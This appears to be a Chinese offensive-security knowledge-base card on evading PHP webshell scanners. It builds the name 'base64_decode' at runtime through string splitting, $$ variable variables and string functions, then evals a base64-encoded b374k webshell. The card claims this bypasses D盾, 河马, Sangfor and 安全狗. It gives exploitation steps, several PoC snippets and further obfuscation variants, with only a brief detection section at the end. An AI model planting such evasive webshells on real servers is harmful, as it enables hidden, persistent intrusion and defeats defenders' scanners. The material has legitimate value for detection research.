---
id: web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass
title: PHP 大马免杀：拆分拼接/$$ 变量变量/字符串函数（strrev、str_replace、ltrim/trim、implode、strtok、strtr、str_ireplace）运行时拼出 base64_decode 再 eval，绕过 D盾/河马/深信服/安全狗
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-string-func-dynamic-function-name-eval-scanner-bypass
tags:
- php
- webshell
- evasion
- scanner-bypass
- base64_decode
- eval
- variable-function
- string-function
- dd-variable
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T08:09:57+08:00'
  notes: 已对照原文全文与29张图片（24张静态图+5张GIF抽样帧，经 img_small 逐张读取）核对：code1~code8 的拆分拼接/$$/strrev/str_replace/ltrim+trim/implode/strtok/strtr/str_ireplace 写法与原文一致；D盾 5 级/河马 2 后门/深信服 Backdoor.PHP.Webshell.I/安全狗 2 风险的查杀结果及分割后在 4 家 WAF 绕过截图与原文一致；已把 $$ 变量变量 PoC 片段按原文 code1 补全（原片段缺 $fuck 定义）；无 CVE，原文无组件版本（仅 WAF 工具版本）未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass/
draft: false
kb_aliases:
- PHP 大马免杀
- PHP webshell 免杀
- 动态函数名 base64_decode
- 字符串函数拼函数名
- $$ 变量变量调用
- D盾 绕过
- 河马 绕过
- 安全狗 webshell 绕过
- 深信服 WebShellKiller 绕过
---

## 一句话结论

把 `eval(base64_decode($code))` 拆开：`base64_decode` 这个函数名不在源码里以完整字面量出现，而是运行时用拆分拼接（`$a='bAsE'; $b='64_dEcODE'; $c=$a.$b;`）、`$$` 变量变量或 `strrev`/`str_replace`/`ltrim`/`trim`/`implode`/`strtok`/`strtr`/`str_ireplace` 等字符串函数拼出来，再以 `$c('code')` 变量函数动态调用、结果交给 `eval`，可绕过 D盾、河马、深信服 WebShellKiller、安全狗对 PHP 大马的静态查杀。

## 原理

- **静态查杀靠特征匹配**：D盾、河马、深信服 WebShellKiller、安全狗等按文本特征判 webshell——文件里出现 `eval(` 与 `base64_decode`、`assert`、`$_POST` 等危险组合/函数名就判后门。原文先测 `<?php $code = '...'; eval(base64_decode($code)); ?>`，四家 WAF 均查杀（D盾报 5 级 已知后门/内嵌后门，深信服报 Backdoor.PHP.Webshell.I，安全狗报 PHP 木马，河马报疑似 PHP 后门）。
- **函数名拆开再拼**：`$a='bAsE'; $b='64_dEcODE'; $c=$a.$b; $d=$c('code'); eval($d);`——源码里没有连续的 `base64_decode` 字面量，`$c('code')` 是 PHP 的变量函数（可变函数）调用，`$c` 的值运行时才确定，关键字特征匹配抓不到函数名。
- **`$$` 变量变量再藏一层**：`$d = "fuck"; $e = $$d('code');` 中 `$$d` 即 `$fuck`（其值为 `base64_decode` 拼出来的函数名），从源码上看函数名仍是间接的。
- **字符串函数生成 `base64_decode`**：原文给出 code1~code8 八个变体，都是运行时拼出 `base64_decode`：
  - strrev：`strrev('EdOcEd_46eSaB')` → `base64_decode`
  - str_replace：`str_replace("s9mf", "", "Bs9mfaSE6s9mf4_Decs9mfOdE")`（去填充 `s9mf`）
  - ltrim+trim：`ltrim('mmmbAsE64_D','m')` . `trim('ecODeiii','i')`
  - implode：`implode("64_de", array('base','code'))`
  - strtok：`strtok("//base64_decode//FuuF", "/")`
  - strtr：`strtr("bask64_mkcomk", "km", "ed")`
  - str_ireplace：`str_ireplace("uuuiii", "4_decode", "base6uuuiii")`
  - 以及 `eval($c.=$b)`、`eval($d=&$c)` 这类把赋值表达式塞进 `eval` 的写法
- **eval 的实参是 base64 串**：`$code` 是 `Ci8qCgliMzc0ayB...`（base64，解出 b374k 大马源码），大马本身不在文件里明文出现。
- **作者提醒**：这些免杀只是思路，一入特征库就失效（“并不永久免杀”）。

## 触发条件

- 目标为 PHP（变量函数 `$c('code')` 在 PHP 5/7 都可用），且能向 Web 目录写入文件。
- 防护为静态 webshell 特征扫描：原文测试 D盾 v2.1.4.4、河马 1.5.0、深信服 WebShellKiller 2017、安全狗 V4.0（另提 OpenRASP WEBDIR+ 在线检测）。
- 大马源码用 base64（或 gzinflate 等）编码后放进 `$code`。

## 利用步骤

1. 把大马（如 b374k）源码 base64 编码为 `$code`。
2. 写 webshell 文件：用拆分拼接、`$$` 变量变量或字符串函数拼出 `base64_decode`，变量函数调用后 eval（code1~8 任选）。
3. 访问 webshell 触发 `eval`，执行 base64 解码后的大马。
4. 用 D盾/河马/深信服/安全狗扫描验证：原文截图显示分割拼接后这 4 家不再报（同目录的 b374k 原马仍报）。

## PoC

```php
<?php
$a = 'bAsE';
$b = '64_dEcODE';
$c = $a.$b;
$d = $c('code');   // base64_decode('code')
eval($d);
```

```php
<?php
$a = 'bAsE';
$b = '64_dEcODE';
$fuck = $a.$b;
$d = "fuck";
$e = $$d('code');  // base64_decode('code')
eval($e);
```

```php
<?php
$a = strrev('EdOcEd_46eSaB');  // base64_decode
$b = $a('code');
eval($b);
```

```php
<?php
$arr = array('base','code');
$a = implode("64_de", $arr);
$b = $a('code');
$c = "\n";
eval($c.=$b);
```

其余：`str_replace` / `ltrim+trim` / `strtok` / `strtr` / `str_ireplace` 写法同构（见原理），把对应字符串函数换成能产出 `base64_decode` 的串即可。

## 变体与关联

- 同类“拼函数名过黑名单”卡：[[web-php-rce-chr-concat-variable-function-blacklist-bypass]]（chr 拼 readfile）、[[web-php-rce-array-column-implode-extract-array-map-webshell-bypass]]（array_column+implode 拼 system）、[[web-php-rce-behinder-strrev-enphp-encoder-scanner-bypass]]（strrev + EnPHP 过 D盾/河马等）。
- 同文卡：远程加载版见 [[web-php-rce-webshell-remote-load-file-get-contents-eval-shrink]]；GIF 尾部追加 + substr 偏移见 [[web-php-rce-webshell-gif-tail-append-substr-offset-remote-load]]。
- 变体：另有 `gzcompress`、`gzencode`、`gzdeflate`、`bzcompress`、`str_rot13` 等编码/压缩函数，及 enphp、phpjm 等在线混淆平台（原文提及）；`eval($c.=$b)`、`eval($d=&$c)` 等赋值表达式写法。
- 边界：进入特征库即失效；也可以用 AST/语义检测识别动态函数调用组合（原文提醒）。

## 检测与防御

- 检测：文件中出现 `$x('...')` 变量函数调用 + `strrev`/`str_replace`/`trim`/`implode`/`strtok`/`strtr`/`str_ireplace` 等字符串函数的异常组合；`eval`/`assert` 实参来自变量而非字面量；`$a='bAsE';$b='64_dEcODE'` 这类大小写混合分片。
- 防御：用 AST/语义级 webshell 检测（看数据流与动态调用）替代纯关键字；禁用 `eval`/`assert` 等；监控 Web 目录写入。
